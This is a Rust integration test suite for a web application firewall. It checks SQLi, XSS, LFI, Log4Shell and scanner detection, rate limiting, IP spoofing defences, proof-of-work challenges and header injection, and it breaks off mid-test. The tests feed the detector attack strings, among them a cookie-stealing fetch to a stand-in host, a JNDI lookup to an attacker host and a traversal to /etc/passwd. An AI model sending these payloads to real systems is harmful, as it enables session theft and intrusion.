#![forbid(unsafe_code)]
#![deny(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing
)]

//! End-to-end WAF & Security integration test suite (`tests/waf_security_integration.rs`).
//!
//! Covers:
//! 1. OWASP CRS SQLi, XSS, LFI, RCE, and scanner UA detection with anomaly threshold & paranoia levels
//! 2. Pre-upstream MIME/method body inspection gate, truncation guard, and zip-bomb defense
//! 3. ReDoS linear-time verification on adversarial backtracking payloads
//! 4. Fixed-capacity sharded GCRA exact burst/flood rate-limiting + CMS heavy-hitter protection
//! 5. IP/CIDR/ASN allow/deny respecting trusted `real_ip` (`X-Forwarded-For`) vs untrusted spoofing
//! 6. Stateless HMAC JS/PoW anti-bot challenge issuance, cookie verification, replay & tamper rejection
//! 7. HTTP request smuggling, path traversal, NUL byte, and CRLF header injection rejection

use std::error::Error;
use std::net::{IpAddr, Ipv4Addr};
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::thread;
use std::time::{Duration, Instant};

use http::{HeaderName, HeaderValue};
use ipnet::IpNet;
use nginora_acme::Http01ChallengeMap;
use nginora_config::{
    AccessRule, DurationSpec, FastCgiConfig, IpBanEntry, JsChallengeConfig, LimitConnZoneConfig,
    LimitExceptConfig, LimitReqDirective, LimitReqZoneConfig, ListenConfig, LocationConfig,
    LocationModifier, NginoraConfig, OnBodyLimit, RateSpec, RuntimeOverlay, SecretString,
    ServerConfig, SizeBytes, WafConfig, WafMode, WafRuleset, compile_from_str,
};
use nginora_proxy::{ContentEncoding, ProxyRuntimeEngine, compress_full_body};
use nginora_router::{UriNormalizeError, normalize_path, normalize_request_uri};
use nginora_telemetry::TelemetryHandle;
use nginora_waf::{
    AccessControlList, AccessDecision, AsnAcl, AsnDecision, AsnRangeEntry, BanDecision,
    BodyGateDecision, CHALLENGE_TOKEN_TTL_SECS, CHALLENGE_VERIFY_PATH, CLEARANCE_COOKIE_NAME,
    ConnLimiter, CrsRuleSet, FloodDecision, FloodDetectorConfig, GcraDecision, GcraTable,
    IpBanTable, JsChallengeEngine, NonceReplayCache, OwnedVerifyChallengeInput, RealIpResolver,
    RequestInspectionInput, RuleCategory, Stage1Input, Stage1Reject, Stage2Input,
    VerifyChallengeOutcome, VolumetricFloodDetector, WafAction, WafEngine, inspect_body_gate,
    is_safe_return_to, join_cookie_headers, normalize_payload, parse_verify_form_body, solve_pow,
    validate_decompressed_body,
};
use pingora_core::protocols::Stream;
use pingora_http::RequestHeader;
use pingora_proxy::{ProxyHttp, Session};
use tokio::io::{AsyncReadExt, AsyncWriteExt, DuplexStream};
use tokio::net::UnixListener;

type TestResult = Result<(), Box<dyn Error>>;

fn baseline_clean_request() -> RequestInspectionInput<'static> {
    RequestInspectionInput {
        method: "POST",
        uri: "/api/v1/orders",
        query: Some("page=1&limit=20"),
        host: Some("api.example.com"),
        user_agent: Some("Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/537.36"),
        cookies: Some("session=opaque_token_98765"),
        extra_headers: &[("Accept", "application/json")],
        content_length: Some(58),
        body: Some(br#"{"sku":"WIDGET-42","qty":3,"note":"standard ground shipping"}"#),
        body_truncated: false,
    }
}

// ============================================================================
// 1. OWASP CRS Detection, Anomaly Thresholds, Paranoia Levels & Body Gate
// ============================================================================

#[test]
fn owasp_crs_categories_thresholds_paranoia_and_modes() -> TestResult {
    let crs_pl1 = CrsRuleSet::compile_with_paranoia(1, &[], &[])?;
    let crs_core = CrsRuleSet::compile(&WafRuleset::CrsCore, &[], &[])?;
    let crs_strict = CrsRuleSet::compile(&WafRuleset::CrsStrict, &[], &[])?;

    let clean = baseline_clean_request();

    // Legitimate traffic bypasses Aho-Corasick pre-filter cleanly with score 0.
    let eval_clean = crs_core.evaluate(&clean, 5);
    assert_eq!(eval_clean.total_score, 0);
    assert!(!eval_clean.threshold_exceeded);
    assert!(eval_clean.matches.is_empty());

    // SQLi: UNION SELECT + obfuscated comments + double URL-encoding
    let sqli_req = RequestInspectionInput {
        query: Some(
            "id=1%2527+UN%2f%2a%2a%2fION+ALL+SEL%2f%2a%2a%2fECT+username,password+FROM+users--",
        ),
        ..clean.clone()
    };
    let eval_sqli = crs_core.evaluate(&sqli_req, 5);
    assert!(eval_sqli.threshold_exceeded);
    assert!(eval_sqli.total_score >= 5);
    assert!(
        eval_sqli
            .matches
            .iter()
            .any(|m| m.category == RuleCategory::Sqli)
    );

    // XSS: script tag, HTML entities, and event handler injection
    let xss_req = RequestInspectionInput {
        body: Some(br#"{"comment":"&lt;script&gt;fetch('https://evil.example/?c='+document.cookie)&lt;/script&gt;"}"#),
        ..clean.clone()
    };
    let eval_xss = crs_core.evaluate(&xss_req, 5);
    assert!(eval_xss.threshold_exceeded);
    assert!(
        eval_xss
            .matches
            .iter()
            .any(|m| m.category == RuleCategory::Xss)
    );

    // LFI: double-encoded directory traversal targeting `/etc/passwd`
    let lfi_req = RequestInspectionInput {
        uri: "/files/%252e%252e%252f%252e%252e%252fetc/passwd",
        ..clean.clone()
    };
    let eval_lfi = crs_core.evaluate(&lfi_req, 5);
    assert!(eval_lfi.threshold_exceeded);
    assert!(
        eval_lfi
            .matches
            .iter()
            .any(|m| m.category == RuleCategory::Lfi)
    );

    // RCE: Log4Shell JNDI lookup in User-Agent & shell metacharacters in query
    let rce_jndi = RequestInspectionInput {
        user_agent: Some("${jndi:ldap://attacker.invalid/a}"),
        ..clean.clone()
    };
    let eval_rce = crs_core.evaluate(&rce_jndi, 5);
    assert!(eval_rce.threshold_exceeded);
    assert!(
        eval_rce
            .matches
            .iter()
            .any(|m| m.category == RuleCategory::Rce)
    );

    // Scanner UA + sensitive dotfile exploit probe
    let scanner_req = RequestInspectionInput {
        uri: "/.env",
        user_agent: Some("sqlmap/1.8.4#stable (https://sqlmap.org)"),
        ..clean.clone()
    };
    let eval_scan = crs_core.evaluate(&scanner_req, 5);
    assert!(eval_scan.threshold_exceeded);
    assert!(
        eval_scan
            .matches
            .iter()
            .any(|m| m.category == RuleCategory::Scanner)
    );

    // Anomaly threshold gating: single SQLi UNION match (score 5) does not trip threshold 12,
    // while combined SQLi + XSS + LFI exceeds threshold 12.
    let single_sqli = RequestInspectionInput {
        method: "GET",
        query: Some("q=union+select+1,2,3"),
        body: None,
        content_length: None,
        ..clean.clone()
    };
    let high_thresh_single = crs_core.evaluate(&single_sqli, 12);
    assert!(high_thresh_single.total_score >= 5);
    assert!(!high_thresh_single.threshold_exceeded);

    let multi_vector = RequestInspectionInput {
        uri: "/%252e%252e%252fetc/passwd",
        query: Some("q=union+select+1"),
        body: Some(br#"{"x":"<script>alert(1)</script>"}"#),
        ..clean.clone()
    };
    let high_thresh_multi = crs_core.evaluate(&multi_vector, 12);
    assert!(high_thresh_multi.total_score >= 12);
    assert!(high_thresh_multi.threshold_exceeded);

    // Paranoia level escalation: PL1/PL2 (`crs_core`) allow numeric IP Host & mild probes
    // that PL3/PL4 (`crs_strict`) flag and block.
    let strict_only_probe = RequestInspectionInput {
        method: "GET",
        host: Some("203.0.113.10:8080"),
        query: Some("tpl=<img src=x>&raw=char(65)"),
        body: None,
        content_length: None,
        ..clean.clone()
    };
    assert_eq!(crs_pl1.evaluate(&strict_only_probe, 5).total_score, 0);
    assert_eq!(crs_core.evaluate(&strict_only_probe, 5).total_score, 0);
    let eval_strict = crs_strict.evaluate(&strict_only_probe, 5);
    assert!(eval_strict.threshold_exceeded);
    assert!(eval_strict.total_score >= 5);

    // Rule exclusion (`exclude_rule 942100;`) suppresses targeted false positive while keeping
    // all other CRS categories active.
    let crs_excl = CrsRuleSet::compile(&WafRuleset::CrsCore, &[942_100], &[])?;
    let excl_eval = crs_excl.evaluate(&single_sqli, 5);
    assert!(!excl_eval.matches.iter().any(|m| m.rule_id == 942_100));
    assert!(crs_excl.evaluate(&xss_req, 5).threshold_exceeded);

    // End-to-end WafEngine mode behavior: `DetectOnly` logs without blocking, `Block` emits 403.
    let mut cfg = NginoraConfig::default();
    cfg.http.servers.push(ServerConfig {
        server_names: vec!["waf.example.com".to_owned()],
        locations: vec![
            LocationConfig {
                pattern: "/detect".to_owned(),
                waf: Some(WafConfig {
                    mode: WafMode::DetectOnly,
                    ruleset: WafRuleset::CrsCore,
                    anomaly_threshold: 5,
                    ..WafConfig::default()
                }),
                ..LocationConfig::default()
            },
            LocationConfig {
                pattern: "/enforce".to_owned(),
                waf: Some(WafConfig {
                    mode: WafMode::Block,
                    ruleset: WafRuleset::CrsCore,
                    anomaly_threshold: 5,
                    ..WafConfig::default()
                }),
                ..LocationConfig::default()
            },
        ],
        ..ServerConfig::default()
    });
    let engine = WafEngine::compile(&cfg, &RuntimeOverlay::default(), None)?;
    let client_ip: IpAddr = "198.51.100.42".parse()?;

    let detect_out = engine.evaluate_stage2(
        engine.policy_for(0, Some(0)),
        &Stage2Input {
            client_ip,
            custom_zone_keys: &[],
            request: sqli_req.clone(),
        },
    );
    assert_eq!(detect_out.action, WafAction::DetectOnly);

    let block_out = engine.evaluate_stage2(
        engine.policy_for(0, Some(1)),
        &Stage2Input {
            client_ip,
            custom_zone_keys: &[],
            request: sqli_req,
        },
    );
    assert_eq!(block_out.action, WafAction::Block);
    assert_eq!(block_out.http_status, 403);

    Ok(())
}

#[test]
fn pre_upstream_body_gate_and_compression_evasion_guards() {
    let mut cfg = WafConfig {
        mode: WafMode::Block,
        ruleset: WafRuleset::CrsStrict,
        anomaly_threshold: 5,
        inspect_body_limit: SizeBytes(2048),
        on_body_limit: OnBodyLimit::InspectPrefix,
        allow_compressed_request_body: false,
        exclude_rules: Vec::new(),
        js_challenge: None,
        ..WafConfig::default()
    };

    // Bodyless methods & binary uploads skip early body buffering for zero-copy streaming,
    // while body-carrying GET requests (`Content-Length > 0`) are inspected (NGN-SEC-009).
    assert_eq!(
        inspect_body_gate(&cfg, "GET", Some("application/json"), None, None),
        BodyGateDecision::SkipZeroCopy
    );
    assert_eq!(
        inspect_body_gate(&cfg, "GET", Some("application/json"), None, Some(128)),
        BodyGateDecision::InspectPlaintext {
            buffer_limit: 2048,
            known_truncated: false,
            on_body_limit: OnBodyLimit::InspectPrefix,
        }
    );
    assert_eq!(
        inspect_body_gate(&cfg, "HEAD", Some("text/plain"), None, Some(0)),
        BodyGateDecision::SkipZeroCopy
    );
    assert_eq!(
        inspect_body_gate(
            &cfg,
            "POST",
            Some("application/octet-stream"),
            None,
            Some(1024)
        ),
        BodyGateDecision::SkipZeroCopy
    );

    // Oversized JSON payload: InspectPrefix flags truncation; Reject413 eliminates bypass.
    assert_eq!(
        inspect_body_gate(&cfg, "POST", Some("application/json"), None, Some(8192)),
        BodyGateDecision::InspectPlaintext {
            buffer_limit: 2048,
            known_truncated: true,
            on_body_limit: OnBodyLimit::InspectPrefix,
        }
    );
    cfg.on_body_limit = OnBodyLimit::Reject413;
    assert_eq!(
        inspect_body_gate(&cfg, "POST", Some("application/json"), None, Some(8192)),
        BodyGateDecision::RejectPayloadTooLarge413
    );

    // Compressed body evasion (`Content-Encoding: gzip`): 415 when disallowed, bounded <= 10:1
    // decompression when enabled.
    cfg.on_body_limit = OnBodyLimit::InspectPrefix;
    assert_eq!(
        inspect_body_gate(
            &cfg,
            "POST",
            Some("application/json"),
            Some("gzip"),
            Some(256)
        ),
        BodyGateDecision::RejectUnsupportedMediaType415
    );
    cfg.allow_compressed_request_body = true;
    assert!(matches!(
        inspect_body_gate(
            &cfg,
            "POST",
            Some("application/json"),
            Some("gzip"),
            Some(256)
        ),
        BodyGateDecision::InspectCompressed {
            max_decompression_ratio: 10,
            ..
        }
    ));

    // 11:1 zip-bomb rejected with 400; 8:1 safe payload accepted.
    let bomb = vec![b'x'; 1_100];
    assert_eq!(
        validate_decompressed_body(100, &bomb, 4096, OnBodyLimit::InspectPrefix),
        Err(400)
    );
    let safe = vec![b'x'; 800];
    assert!(validate_decompressed_body(100, &safe, 4096, OnBodyLimit::InspectPrefix).is_ok());
}

// ============================================================================
// 2. ReDoS Linear-Time Verification
// ============================================================================

#[test]
fn redos_linear_time_adversarial_inputs_complete_quickly() -> TestResult {
    let crs_strict = CrsRuleSet::compile(&WafRuleset::CrsStrict, &[], &[])?;

    let make_adversarial = |scale: usize| -> String {
        format!(
            "<script {} onerror={} union {} select {} ' or {} ../..{} ${{{}",
            "a".repeat(scale),
            "(".repeat(scale / 2),
            " ".repeat(scale),
            "/**/".repeat(scale / 4),
            "1=1 ".repeat(scale / 4),
            "/a".repeat(scale / 4),
            "jndi:ldap://".repeat((scale / 32).max(1)),
        )
    };

    // Warm up once before timing.
    let warmup = make_adversarial(512);
    let _ = crs_strict.evaluate(
        &RequestInspectionInput {
            method: "POST",
            uri: "/api/v1/search",
            host: Some("api.example.com"),
            user_agent: Some("Mozilla/5.0"),
            body: Some(warmup.as_bytes()),
            content_length: Some(warmup.len() as u64),
            ..RequestInspectionInput::default()
        },
        5,
    );

    // Evaluate medium (~12 KiB) and large (~64 KiB) pathological backtracking traps.
    // Rust's `regex` NFA/DFA guarantees O(n) execution — both must finish in milliseconds.
    let payload_small = make_adversarial(2_048);
    let t_small = Instant::now();
    let eval_small = crs_strict.evaluate(
        &RequestInspectionInput {
            method: "POST",
            uri: "/api/v1/search",
            host: Some("api.example.com"),
            user_agent: Some("Mozilla/5.0"),
            body: Some(payload_small.as_bytes()),
            content_length: Some(payload_small.len() as u64),
            ..RequestInspectionInput::default()
        },
        5,
    );
    let elapsed_small = t_small.elapsed();
    assert!(eval_small.threshold_exceeded);

    let payload_large = make_adversarial(12_288);
    let t_large = Instant::now();
    let eval_large = crs_strict.evaluate(
        &RequestInspectionInput {
            method: "POST",
            uri: "/api/v1/search",
            host: Some("api.example.com"),
            user_agent: Some("Mozilla/5.0"),
            body: Some(payload_large.as_bytes()),
            content_length: Some(payload_large.len() as u64),
            ..RequestInspectionInput::default()
        },
        5,
    );
    let elapsed_large = t_large.elapsed();
    assert!(eval_large.threshold_exceeded);

    assert!(
        elapsed_small < Duration::from_millis(100),
        "small ReDoS payload took too long: {elapsed_small:?}"
    );
    assert!(
        elapsed_large < Duration::from_millis(250),
        "large ReDoS payload took too long (possible super-linear regex): {elapsed_large:?}"
    );

    Ok(())
}

// ============================================================================
// 3. Fixed-Capacity Sharded GCRA Rate Limiter & CMS Volumetric Flood Guard
// ============================================================================

#[test]
fn gcra_exact_burst_pacing_bounded_eviction_and_cms_flood() -> TestResult {
    let t0 = Instant::now();
    let zone = LimitReqZoneConfig {
        name: "edge_rl".to_owned(),
        key: "$binary_remote_addr".to_owned(),
        memory_size: SizeBytes(64 * 1024), // fixed 64 KiB cap (4,096 slots)
        rate: RateSpec {
            requests: 20,
            period: DurationSpec::from_secs(1), // T = 50ms
        },
    };
    let table = GcraTable::new_at(&zone, t0);

    // Exact burst + nodelay: 1 steady + 4 burst = 5 allowed immediately, 6th rejected 429
    let nodelay_dir = LimitReqDirective {
        zone: "edge_rl".to_owned(),
        burst: 4,
        nodelay: true,
        delay: None,
        dry_run: false,
    };
    for rem in (0..=4).rev() {
        assert_eq!(
            table.check_at("198.51.100.1", &nodelay_dir, 429, t0),
            GcraDecision::Allow {
                sleep: Duration::ZERO,
                remaining_burst: rem,
            }
        );
    }
    assert_eq!(
        table.check_at("198.51.100.1", &nodelay_dir, 429, t0),
        GcraDecision::Rejected {
            retry_after: Duration::from_millis(50),
            status: 429,
        }
    );

    // Exact recovery after 1 emission interval (50ms)
    assert!(
        table
            .check_at(
                "198.51.100.1",
                &nodelay_dir,
                429,
                t0 + Duration::from_millis(50)
            )
            .is_allowed()
    );

    // Exact `delay=2` pacing sleeps: 0ms, 0ms, 0ms, 50ms, 100ms, then 503
    let delay_dir = LimitReqDirective {
        zone: "edge_rl".to_owned(),
        burst: 4,
        nodelay: false,
        delay: Some(2),
        dry_run: false,
    };
    for expected_ms in [0_u64, 0, 0, 50, 100] {
        match table.check_at("198.51.100.2", &delay_dir, 503, t0) {
            GcraDecision::Allow { sleep, .. } => {
                assert_eq!(sleep, Duration::from_millis(expected_ms));
            }
            other => return Err(format!("expected Allow, got {other:?}").into()),
        }
    }
    assert!(matches!(
        table.check_at("198.51.100.2", &delay_dir, 503, t0),
        GcraDecision::Rejected { status: 503, .. }
    ));

    // OOM-proof fixed-capacity eviction under 50,000 unique randomized spoofed botnet IPs
    // against a 4,096-slot table (> 12x over-subscription).
    let flood_start = Instant::now();
    for i in 0..50_000_u32 {
        let ip = Ipv4Addr::from(0x0a00_0000_u32.saturating_add(i)).to_string();
        let _ = table.check_at(&ip, &nodelay_dir, 429, t0);
    }
    assert!(
        flood_start.elapsed() < Duration::from_secs(2),
        "50k spoofed-IP GCRA inserts should remain fast O(1) with fixed-capacity eviction"
    );

    // Multi-threaded ConnLimiter RAII guard guarantees zero leak across worker threads.
    let conn_limiter = Arc::new(ConnLimiter::new(&LimitConnZoneConfig {
        name: "conn_per_ip".to_owned(),
        key: "$binary_remote_addr".to_owned(),
        memory_size: SizeBytes(64 * 1024),
    }));
    let mut handles = Vec::new();
    for _ in 0..8 {
        let cl = Arc::clone(&conn_limiter);
        handles.push(thread::spawn(move || {
            for _ in 0..50 {
                if let Ok(guard) = cl.try_acquire("203.0.113.99", 4) {
                    drop(guard);
                }
            }
        }));
    }
    for h in handles {
        h.join().map_err(|_| "worker thread panicked")?;
    }
    assert_eq!(conn_limiter.active_count("203.0.113.99"), 0);

    // `pingora-limits` CMS volumetric heavy-hitter flood detector
    let detector = VolumetricFloodDetector::new(FloodDetectorConfig {
        window: Duration::from_secs(1),
        max_rps_per_ip: 25.0,
        max_inflight_per_ip: 3,
        extreme_drop_multiplier: 2.0,
    });
    let heavy_ip: IpAddr = "203.0.113.200".parse()?;
    let mut guards = Vec::new();
    for _ in 0..3 {
        match detector.check_ip(heavy_ip) {
            FloodDecision::Allow { guard, .. } => guards.push(guard),
            other => {
                return Err(format!("expected Allow within inflight cap, got {other:?}").into());
            }
        }
    }
    // 4th concurrent in-flight request trips CMS heavy-hitter detector!
    assert!(matches!(
        detector.check_ip(heavy_ip),
        FloodDecision::FloodDetected { .. }
    ));
    guards.clear();

    // High-RPS burst from same IP trips CMS rate threshold without unbounded memory growth.
    let mut tripped_rate = false;
    for _ in 0..150 {
        match detector.check_ip(heavy_ip) {
            FloodDecision::Allow { guard, .. } => drop(guard),
            FloodDecision::FloodDetected { .. } => {
                tripped_rate = true;
                break;
            }
        }
    }
    assert!(
        tripped_rate,
        "CMS heavy-hitter rate tripwire must trigger under 150 rapid requests (limit 25 rps)"
    );

    Ok(())
}

// ============================================================================
// 4. IP/CIDR/ASN Allow/Deny & Trusted `real_ip` Anti-Spoofing
// ============================================================================

#[test]
fn ip_cidr_allow_deny_and_trusted_real_ip_anti_spoofing() -> TestResult {
    let resolver = RealIpResolver::compile(
        &["10.0.0.0/8".to_owned(), "172.16.0.0/12".to_owned()],
        Some("X-Forwarded-For"),
        true,
    )?;

    // Untrusted external attacker trying to spoof a whitelisted internal IP via X-Forwarded-For
    // MUST be ignored so they cannot bypass CIDR bans or ACLs!
    let attacker_peer: IpAddr = "198.51.100.66".parse()?;
    let spoofed = resolver.resolve(attacker_peer, false, None, Some("10.0.0.5, 127.0.0.1"));
    assert_eq!(spoofed, attacker_peer);

    // Trusted edge proxy forwarding real client + untrusted spoofed leftmost entry:
    // right-to-left recursive stripping stops at first untrusted hop (`203.0.113.42`).
    let trusted_lb: IpAddr = "10.20.30.40".parse()?;
    let real_client: IpAddr = "203.0.113.42".parse()?;
    let resolved = resolver.resolve(
        trusted_lb,
        false,
        None,
        Some("10.0.0.1, 203.0.113.42, 172.16.5.4, 10.1.2.3"),
    );
    assert_eq!(resolved, real_client);

    // Nginx first-match-wins ACL + dual-stack IPv4-mapped IPv6 canonicalization
    let acl = AccessControlList::compile(&[
        AccessRule::Allow("203.0.113.42/32".to_owned()),
        AccessRule::Deny("203.0.113.0/24".to_owned()),
        AccessRule::Deny("198.51.100.66".to_owned()),
        AccessRule::Allow("all".to_owned()),
    ])?;
    assert_eq!(acl.check(real_client), AccessDecision::Allow);
    assert_eq!(acl.check("203.0.113.99".parse()?), AccessDecision::Deny);
    assert_eq!(
        acl.check("::ffff:203.0.113.99".parse()?),
        AccessDecision::Deny
    );
    assert_eq!(acl.check(spoofed), AccessDecision::Deny);

    // Dynamic TTL ban table + inline monotonic pruning
    let t0 = Instant::now();
    let u0 = 1_720_000_000_u64;
    let ban = IpBanEntry {
        cidr: "198.51.100.0/24".parse::<IpNet>()?,
        expires_at_unix: Some(u0 + 45),
        reason: "credential-stuffing".to_owned(),
        created_by: "admin-api".to_owned(),
    };
    let ban_table = IpBanTable::compile_at([&ban], t0, u0);
    assert!(matches!(
        ban_table.check_at(attacker_peer, t0 + Duration::from_secs(10), u0 + 10),
        BanDecision::Banned { .. }
    ));
    assert!(matches!(
        ban_table.check_at(
            "::ffff:198.51.100.66".parse()?,
            t0 + Duration::from_secs(10),
            u0 + 10
        ),
        BanDecision::Banned { .. }
    ));
    assert_eq!(
        ban_table.check_at(attacker_peer, t0 + Duration::from_secs(45), u0 + 45),
        BanDecision::Allowed
    );

    // Stage-1 WafEngine integration: untrusted peer spoofing XFF to an allowed IP is still
    // banned; trusted proxy forwarding a banned IP is caught in Stage 1.
    let mut cfg = NginoraConfig::default();
    cfg.http.set_real_ip_from = vec!["10.0.0.0/8".to_owned()];
    cfg.http.real_ip_header = Some("X-Forwarded-For".to_owned());
    cfg.http.real_ip_recursive = true;

    let mut overlay = RuntimeOverlay::default();
    overlay.ip_bans.insert(
        "198.51.100.66/32".to_owned(),
        IpBanEntry {
            cidr: "198.51.100.66/32".parse()?,
            expires_at_unix: None,
            reason: "scanner".to_owned(),
            created_by: "ops".to_owned(),
        },
    );
    let waf = WafEngine::compile(&cfg, &overlay, None)?;

    let spoof_attempt = waf.evaluate_stage1(&Stage1Input {
        peer_ip: attacker_peer,
        is_unix_peer: false,
        proxy_protocol_ip: None,
        real_ip_header_value: Some("203.0.113.42"),
    });
    assert_eq!(spoof_attempt.client_ip, attacker_peer);
    assert!(matches!(
        spoof_attempt.early_reject,
        Some(Stage1Reject::IpBanned { status: 403, .. })
    ));

    let behind_trusted_lb = waf.evaluate_stage1(&Stage1Input {
        peer_ip: trusted_lb,
        is_unix_peer: false,
        proxy_protocol_ip: None,
        real_ip_header_value: Some("198.51.100.66, 10.0.0.9"),
    });
    assert_eq!(behind_trusted_lb.client_ip, attacker_peer);
    assert!(matches!(
        behind_trusted_lb.early_reject,
        Some(Stage1Reject::IpBanned { status: 403, .. })
    ));

    // ASN longest-prefix blocking
    let asn_acl = AsnAcl::compile(
        &[AsnRangeEntry {
            cidr: "198.51.100.0/24".parse()?,
            asn: 64512,
            country_code: Some(*b"XX"),
        }],
        [64512],
        None,
        [],
    );
    assert_eq!(asn_acl.check(attacker_peer), AsnDecision::DenyAsn(64512));

    Ok(())
}

// ============================================================================
// 5. JS/PoW Anti-Bot Challenge Issuance, Cookie Verification & Replay/Tamper Rejection
// ============================================================================

#[test]
fn js_pow_challenge_issuance_verification_tamper_and_replay_rejection() -> TestResult {
    let secret_raw = "nginora-integration-test-hmac-secret-key-0123456789";
    let js_cfg = JsChallengeConfig {
        difficulty: 8,
        cookie_ttl: DurationSpec::from_secs(900),
        secret_file: None,
        secret: Some(SecretString::new(secret_raw)),
    };
    let engine = JsChallengeEngine::compile(&js_cfg, None)?;

    // Secret redaction invariant
    let dbg_str = format!("{engine:?}");
    assert!(dbg_str.contains("[REDACTED]"));
    assert!(!dbg_str.contains(secret_raw));

    let ip_a: IpAddr = "203.0.113.10".parse()?;
    let ip_b: IpAddr = "203.0.113.11".parse()?;
    let ua_a = "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/128.0";
    let ua_b = "curl/8.7.1";
    let now = 1_730_000_000_u64;

    // Issue challenge page
    let page = engine.generate_challenge_at(ip_a, "/checkout?step=2", 503, now);
    assert_eq!(page.status, 503);
    assert!(page.html.len() < 4096);
    assert!(page.html.contains(CHALLENGE_VERIFY_PATH));

    // Solve PoW
    let Some(solution) = solve_pow(&page.challenge_token, page.difficulty, 500_000) else {
        return Err("failed to solve difficulty-8 PoW".into());
    };

    // 1. Open-redirect rejection on unsafe `return_to`
    assert!(!is_safe_return_to("//evil.example/steal"));
    assert!(!is_safe_return_to("https://evil.example/steal"));
    assert!(!is_safe_return_to("/\\evil.example"));
    assert!(is_safe_return_to("/checkout?step=2"));
    let bad_redirect = OwnedVerifyChallengeInput {
        challenge_token: page.challenge_token.clone(),
        solution_nonce: solution.clone(),
        return_to: "//evil.example/phish".to_owned(),
    };
    assert_eq!(
        engine.verify_submission_at(&bad_redirect, ip_a, ua_a, true, now + 1),
        VerifyChallengeOutcome::InvalidReturnTo
    );

    // 2. Tampered HMAC token rejected
    let mut tampered_token = page.challenge_token.clone();
    let replacement = if tampered_token.ends_with('a') {
        'b'
    } else {
        'a'
    };
    tampered_token.pop();
    tampered_token.push(replacement);
    let tampered_sub = OwnedVerifyChallengeInput {
        challenge_token: tampered_token,
        solution_nonce: solution.clone(),
        return_to: "/checkout?step=2".to_owned(),
    };
    assert_eq!(
        engine.verify_submission_at(&tampered_sub, ip_a, ua_a, true, now + 1),
        VerifyChallengeOutcome::InvalidOrExpiredToken
    );

    // 3. Wrong IP trying to redeem another client's token -> rejected
    let valid_sub = OwnedVerifyChallengeInput {
        challenge_token: page.challenge_token.clone(),
        solution_nonce: solution.clone(),
        return_to: "/checkout?step=2".to_owned(),
    };
    assert_eq!(
        engine.verify_submission_at(&valid_sub, ip_b, ua_a, true, now + 1),
        VerifyChallengeOutcome::InvalidOrExpiredToken
    );

    // 4. Expired challenge token (> 120s TTL) -> rejected
    assert_eq!(
        engine.verify_submission_at(
            &valid_sub,
            ip_a,
            ua_a,
            true,
            now + CHALLENGE_TOKEN_TTL_SECS + 5
        ),
        VerifyChallengeOutcome::InvalidOrExpiredToken
    );

    // 5. Insufficient PoW solution -> rejected
    let bad_pow = OwnedVerifyChallengeInput {
        challenge_token: page.challenge_token.clone(),
        solution_nonce: "definitely-not-a-valid-nonce-zzzzzz".to_owned(),
        return_to: "/checkout?step=2".to_owned(),
    };
    if engine.verify_submission_at(&bad_pow, ip_a, ua_a, true, now + 1)
        != VerifyChallengeOutcome::InsufficientWork
    {
        // Only possible with 1/256 chance; try a second deterministic nonce.
        let bad_pow2 = OwnedVerifyChallengeInput {
            solution_nonce: "second-invalid-nonce-999999".to_owned(),
            ..bad_pow
        };
        assert_eq!(
            engine.verify_submission_at(&bad_pow2, ip_a, ua_a, true, now + 1),
            VerifyChallengeOutcome::InsufficientWork
        );
    }

    // 6. Form parser round-trip + valid submission -> 303 + clearance cookie
    let form_body = format!(
        "challenge_token={}&solution_nonce={solution}&return_to=%2Fcheckout%3Fstep%3D2",
        page.challenge_token
    );
    let Some(parsed_form) = parse_verify_form_body(form_body.as_bytes()) else {
        return Err("failed to parse valid challenge verify form body".into());
    };
    let cookie_value = match engine.verify_submission_at(&parsed_form, ip_a, ua_a, true, now + 2) {
        VerifyChallengeOutcome::Verified {
            status,
            redirect_location,
            set_cookie_header,
            cookie_value,
        } => {
            assert_eq!(status, 303);
            assert_eq!(redirect_location, "/checkout?step=2");
            assert!(set_cookie_header.contains("HttpOnly;"));
            assert!(set_cookie_header.contains("Secure;"));
            assert!(set_cookie_header.contains("SameSite=Lax"));
            cookie_value
        }
        other => return Err(format!("expected Verified, got {other:?}").into()),
    };

    // 7. Replay attack with the exact same solved token -> ReplayDetected!
    assert_eq!(
        engine.verify_submission_at(&parsed_form, ip_a, ua_a, true, now + 3),
        VerifyChallengeOutcome::ReplayDetected
    );

    // 8. Clearance cookie verification: valid for (ip_a, ua_a), rejected on tamper/IP/UA/expiry
    let cookie_hdr = format!("{CLEARANCE_COOKIE_NAME}={cookie_value}");
    assert!(engine.has_valid_clearance_cookie_at(Some(&cookie_hdr), ip_a, Some(ua_a), now + 10));
    assert!(!engine.has_valid_clearance_cookie_at(Some(&cookie_hdr), ip_b, Some(ua_a), now + 10));
    assert!(!engine.has_valid_clearance_cookie_at(Some(&cookie_hdr), ip_a, Some(ua_b), now + 10));
    assert!(!engine.has_valid_clearance_cookie_at(Some(&cookie_hdr), ip_a, Some(ua_a), now + 905));

    // Flipping a single character of the clearance cookie HMAC MUST fail constant-time check.
    let mut tampered_cookie = cookie_value;
    let flip = if tampered_cookie.ends_with('0') {
        '1'
    } else {
        '0'
    };
    tampered_cookie.pop();
    tampered_cookie.push(flip);
    let tampered_hdr = format!("{CLEARANCE_COOKIE_NAME}={tampered_cookie}");
    assert!(!engine.has_valid_clearance_cookie_at(Some(&tampered_hdr), ip_a, Some(ua_a), now + 10));

    Ok(())
}

// ============================================================================
// 6. HTTP Request Smuggling, Path Traversal & CRLF Header Injection Rejection
// ============================================================================

#[test]
fn http_smuggling_crlf_header_injection_and_uri_traversal_rejected() -> TestResult {
    // 1. CRLF / header splitting injection MUST be rejected by `http::HeaderValue`,
    //    `http::HeaderName`, and `pingora_http::RequestHeader`!
    assert!(HeaderValue::from_str("ok\r\nX-Injected: pwned").is_err());
    assert!(HeaderValue::from_str("ok\nX-Injected: pwned").is_err());
    assert!(HeaderValue::from_str("ok\rX-Injected: pwned").is_err());
    assert!(HeaderName::from_bytes(b"X-Bad\r\nName").is_err());

    let mut req_hdr = RequestHeader::build("GET", b"/api/v1/items", None)?;
    assert!(req_hdr.insert_header("X-Test", "good\r\nEvil: 1").is_err());
    assert!(req_hdr.insert_header("X-Test", "good\nEvil: 1").is_err());
    assert!(req_hdr.insert_header("X-Bad\r\nKey", "value").is_err());

